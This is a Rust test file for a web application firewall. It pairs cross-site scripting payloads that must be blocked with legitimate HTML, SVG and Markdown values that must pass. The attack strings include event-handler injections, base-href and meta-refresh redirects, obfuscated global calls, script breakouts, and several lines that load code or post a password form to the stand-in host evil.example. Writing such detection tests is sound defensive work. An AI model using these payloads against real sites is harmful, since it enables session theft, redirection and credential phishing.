//! Cross-site scripting read from the markup's structure and from script syntax, each
//! beside the legitimate values it must let through: rich-text bodies (images, embeds,
//! SVG icons, e-mail templates), Markdown and code in prose. The legitimate values are
//! made up in the shape of real traffic; none is copied from a data set.

use pattern_guard_waf::{HttpRequest, Inspector};

const BLOCK: f64 = 7.0;

fn score(w: &Inspector, location: &str, v: &str) -> f64 {
    w.inspect_value(location, v, false).map_or(0.0, |f| f.score)
}

fn blocks(w: &Inspector, location: &str, v: &str) {
    let s = score(w, location, v);
    assert!(s >= BLOCK, "{location} {v:?} scored {s}");
}

fn passes(w: &Inspector, location: &str, v: &str) {
    let s = score(w, location, v);
    assert!(s < BLOCK, "{location} {v:?} scored {s}");
}

/// An event handler where the tokenizer finds one: glued to a quoted value, after a `>`
/// inside a quoted value, with a namespace prefix.
#[test]
fn event_handlers_as_the_tokenizer_reads_them() {
    let w = Inspector::new();
    for loc in ["query:q", "json.body"] {
        for attack in [
            "<x 1='1'onxxx=1",
            "<x 1=\">\" onxxx=1",
            "<p title=\">\"onmouseover=alert(1)>x</p>",
            "<x a=\">\" b onpointerrawupdate=import('//evil.example/x.js')>",
            "<x:template xmlns:x=\"http://www.wapforum.org/2001/wml\" x:ontimer=\"alert(1)\">",
        ] {
            blocks(&w, loc, attack);
        }
    }
    for legit in [
        "<a href=/help data-online=yes aria-label=\"Online help\">Help</a>",
        "<div class=toggle data-on-click=menu v-on:click=open>Menu</div>",
    ] {
        passes(&w, "json.body", legit);
    }
}

/// `<base href>` moves the page's relative URLs (scripts too) to another host; a meta
/// refresh with a URL navigates. A template's `<base target>`, its content type and an
/// automatic reload are neither.
#[test]
fn base_href_and_meta_refresh() {
    let w = Inspector::new();
    for (loc, attack) in [
        ("query:q", "<base href=//evil.example/>"),
        ("query:q", "<BASE dsfds HREF / ="),
        (
            "json.body",
            "<p>hi</p><base href=\"https://evil.example/\">",
        ),
        (
            "query:q",
            "<meta http-equiv=\"refresh\" content=\"0;url=https://evil.example/\">",
        ),
        (
            "body:payload",
            "<meta http-equiv=\"refresh\" content=\"0; http://evil.example/?</a>",
        ),
        ("body:var", "<meta http-equiv=\"refresh\""),
    ] {
        blocks(&w, loc, attack);
    }
    for legit in [
        "<base target=_blank><p>Links open in a new tab.</p>",
        // a session-replay tool's copy of a single-page app: its base is a path
        "<head><meta name=\"viewport\" content=\"width=device-width\"><title>Review and pay</title><base href=\"/complete-purchase\"><link rel=\"stylesheet\" href=\"styles.css\"></head>",
        "<meta http-equiv=Content-Type content=\"text/html; charset=utf-8\">",
        "<meta http-equiv=refresh content=600><p>Live scores</p>",
        "<html><head><meta http-equiv=\"Content-Type\" content=\"text/html; charset=utf-8\"><meta http-equiv=\"refresh\" content=\"600\"><meta name=\"viewport\" content=\"width=device-width\"></head><body><table role=\"presentation\"><tr><td>Hello</td></tr></table></body></html>",
        "<head><base target=\"_blank\"></head><body><p>Links open in a new tab.</p></body>",
    ] {
        passes(&w, "json.template", legit);
    }
}

/// The head of a page as analytics and SEO tools send it (in a query, base64 or not):
/// a title, a description, a canonical link. Such `<meta>` and `<link>` tags name the
/// page and set nothing; after a breakout, a refresh, a referrer policy or a style
/// sheet still counts.
#[test]
fn page_head_metadata_sets_nothing() {
    let w = Inspector::new();
    let head = "<title>Cart | Shop</title><meta name=\"description\" content=\"Add your products to the cart.\"><link rel=\"canonical\" href=\"https://shop.example/cart\"><h1 style=\"visibility: hidden\"></h1>";
    let b64 = |s: &str| {
        const A: &[u8] = b"ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
        let mut out = String::new();
        for c in s.as_bytes().chunks(3) {
            let n = c
                .iter()
                .enumerate()
                .fold(0u32, |n, (i, &b)| n | (u32::from(b) << (16 - 8 * i)));
            for i in 0..4 {
                out.push(if i <= c.len() {
                    A[((n >> (18 - 6 * i)) & 63) as usize] as char
                } else {
                    '='
                });
            }
        }
        out
    };
    for legit in [
        head.to_string(),
        b64(head),
        "{\"meta\":{\"url\":\"https://news.example/><meta property=\",\"path\":\"/><meta property=\",\"title\":\"News\"}}".to_string(),
    ] {
        passes(&w, "query:c", &legit);
    }
    for attack in [
        "\"><meta http-equiv=\"refresh\" content=\"0;url=https://evil.example/\">",
        "\"><meta name=\"referrer\" content=\"unsafe-url\">",
        "\"><meta http-equiv=\"set-cookie\" content=\"sid=attacker\">",
        "\"><link rel=\"stylesheet\" href=\"https://evil.example/x.css\">",
        "'><link rel=import href=//evil.example/x.html>",
    ] {
        blocks(&w, "query:c", attack);
        blocks(&w, "query:c", &b64(attack));
    }
}

/// A frame, embed or object that shows an HTML, SVG or XML document from a `data:` URI
/// runs its script. Images, SVG ones included, and PDF previews run none.
#[test]
fn data_documents_in_frames() {
    let w = Inspector::new();
    for (loc, attack) in [
        (
            "json.body",
            "<embed src=\"data:image/svg+xml;base64,PHN2ZyBvbmxvYWQ9YWxlcnQoMSk+\">",
        ),
        (
            "query:q",
            "<object data=data:application/xhtml+xml;base64,PHgvPg== width=9>",
        ),
        ("json.body", "<iframe src=' data:text/xml,<x/>'>"),
    ] {
        blocks(&w, loc, attack);
    }
    for legit in [
        "<img src=\"data:image/svg+xml;base64,PHN2Zz48cGF0aCBkPSJtMCAwIi8+PC9zdmc+\" alt=\"chart\">",
        "<embed src=\"data:application/pdf;base64,JVBERi0xLjQKJcOkw7zDtsOf\" type=\"application/pdf\">",
        "<iframe src=\"https://www.youtube.com/embed/abc\" allowfullscreen></iframe>",
        "<p><img src=\"data:image/svg+xml;base64,PHN2Zz48cGF0aCBkPSJtMCAwIi8+PC9zdmc+\" alt=\"chart\"></p><p>Figure 1</p>",
        "<p><iframe src=\"https://www.youtube.com/embed/abc\" allowfullscreen=\"true\"></iframe></p>",
    ] {
        passes(&w, "json.body", legit);
    }
}

/// The document in a base64 `data:` URI of an HTML or script type is read: what a frame
/// or link would show. Images in rich text, SVG ones included, are pictures.
#[test]
fn base64_data_documents_are_read() {
    let w = Inspector::new();
    for (loc, attack) in [
        (
            "query:q",
            "data:text/html;base64,PHN2Zy9vbmxvYWQ9YWxlcnQoMik+",
        ),
        (
            "json.link",
            "data:text/html;charset=utf-8;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==",
        ),
        (
            "json.href",
            "<a href='data:application/xhtml+xml;base64,PHggb25tb3VzZW92ZXI9YWxlcnQoMSk+'>x</a>",
        ),
    ] {
        blocks(&w, loc, attack);
    }
    // an SVG with an embedded raster image, as drawing programs export it
    let svg = "PHN2ZyB4bWxucz0iaHR0cDovL3d3dy53My5vcmcvMjAwMC9zdmciPjxpbWFnZSB4bGluazpocmVmPSJkYXRhOmltYWdlL3BuZztiYXNlNjQsaVZCT1IiLz48L3N2Zz4=";
    for legit in [
        format!("<img src=\"data:image/svg+xml;base64,{svg}\" alt=\"chart\">"),
        "<img src=\"data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNkYPhfDwAChwGA60e6kgAAAABJRU5ErkJggg==\">".to_string(),
    ] {
        passes(&w, "json.body", &legit);
    }
}

/// An SVG animation that writes script into an event handler attribute; animations of
/// presentation attributes are drawings.
#[test]
fn svg_animation_of_an_event_handler() {
    let w = Inspector::new();
    for attack in [
        "<set attributeName=\"onmouseover\" to=\"alert(1)\"/>",
        "<animate attributeName=\"onunload\" to=\"alert(1)\"/>",
        "<animate to=alert(1) attributename=onbegin dur=1s>",
    ] {
        blocks(&w, "query:q", attack);
        blocks(&w, "json.body", attack);
    }
    for legit in [
        "<animate attributeName=\"opacity\" from=\"0\" to=\"1\" dur=\"1s\" repeatCount=indefinite />",
        "<set attributeName=\"fill\" to=\"red\" begin=click>",
        "<svg viewBox=\"0 0 24 24\"><circle r=\"9\"><animate attributeName=\"opacity\" from=\"0\" to=\"1\" dur=\"1s\" repeatCount=\"indefinite\"/></circle></svg>",
        "<svg><rect width=\"9\" height=\"9\"><set attributeName=\"fill\" to=\"red\" begin=\"click\"/></rect></svg>",
    ] {
        passes(&w, "json.body", legit);
    }
}

/// A global reached through parentheses (`(document)["cookie"]`) or called by a name the
/// payload computes (`top[…](1)`); Markdown links and prose with brackets are neither.
#[test]
fn globals_through_parentheses_and_computed_names() {
    let w = Inspector::new();
    for attack in [
        "(document)[\"cookie\"]",
        "(document/*foo*/)[\"cookie\"]",
        "top[8680439..toString(30)](1)",
        "self[atob('YWxlcnQ=')](1)",
        "(window)[`al`+`ert`](1)",
    ] {
        blocks(&w, "json.q", attack);
    }
    for legit in [
        "Back to top[1](#top), and see the parent[2](notes) section",
        "Set the window [width] (in pixels) and the top [margin] (in points)",
        "| top[0] | self[1] |",
    ] {
        passes(&w, "json.body", legit);
    }
}

/// A value that ends the page's script statement or block, calls, and comments out the
/// rest of the line: the shape of scanners' script-context probes. Code in prose opens
/// what it closes.
#[test]
fn script_statement_breakout() {
    let w = Inspector::new();
    for attack in [
        "48e71;alert(1)//503466e3",
        "a29b1;alert(888)//a62b7156d82",
        "}alert(/x/);{//",
        "1;confirm(1)<!--",
    ] {
        blocks(&w, "json.q", attack);
    }
    for legit in [
        "function save(){ store(); } alert(\"saved\"); // done",
        "if (ok) { next(); }; alert(msg); // show it",
        "Step 3; alert (the on-call team) // see the runbook",
    ] {
        passes(&w, "json.body", legit);
    }
}

/// Rich text in a request body: a quote that ends an attribute of the value's own tag
/// breaks out of nothing. A quote in text before `>` and a tag, or before an event
/// handler, still does, in a body as in a URL.
#[test]
fn rich_text_bodies_are_not_breakouts() {
    let w = Inspector::new();
    let request = |ct: &str, body: &str| {
        w.inspect(&HttpRequest {
            path_and_query: "/api/posts",
            headers: &[],
            content_type: Some(ct),
            body: body.as_bytes(),
        })
    };
    let rich = [
        r#"<p>Hello <img src="https://cdn.example.com/a.png" alt="logo"><br></p>"#,
        r#"<table style="width:100%"><tr><td><img src="/uploads/x.png" width="300" /></td></tr></table><p>Caption</p>"#,
        r#"<video controls="controls" width="400"><source src="movie.mp4" type="video/mp4"></video>"#,
        r#"<p><iframe width="560" height="315" src="https://www.youtube.com/embed/abc" allowfullscreen="true"></iframe></p>"#,
        r#"<details open="open"><summary>More</summary><p>text</p></details>"#,
        r#"<link rel="stylesheet" href="https://fonts.googleapis.com/css?family=Roboto"><p>x</p>"#,
        r#"<span class="icon"><svg viewBox="0 0 24 24" width="16"><path d="M0 0h24v24H0z"/></svg></span> Done"#,
        r#"<!--[if mso]><table><tr><td style="width:600px"><![endif]--><img src="logo.png" alt=""><p>Hi</p>"#,
    ];
    for html in rich {
        let json = serde_json::json!({ "title": "Post", "body": html }).to_string();
        let r = request("application/json", &json);
        assert!(r.max_score() < BLOCK, "{html}: {:?}", r.findings);
        let mut encoded = String::new();
        for b in html.bytes() {
            encoded.push('%');
            encoded.push_str(&format!("{b:02X}"));
        }
        let r = request(
            "application/x-www-form-urlencoded",
            &format!("title=Post&body={encoded}"),
        );
        assert!(r.max_score() < BLOCK, "{html}: {:?}", r.findings);
    }
    for attack in [
        r#""><iframe src=//evil.example/>"#,
        r#"x' /> <form action=//evil.example><input name=pw>"#,
        r#"<b>hi</b>"><img src=x>"#,
        r#"x" onfocus=alert(1) autofocus x=""#,
        r#"' formaction=//evil.example x='"#,
    ] {
        let json = serde_json::json!({ "body": attack }).to_string();
        let r = request("application/json", &json);
        assert!(r.max_score() >= BLOCK, "{attack}: {:?}", r.findings);
        blocks(&w, "query:q", attack);
    }
}
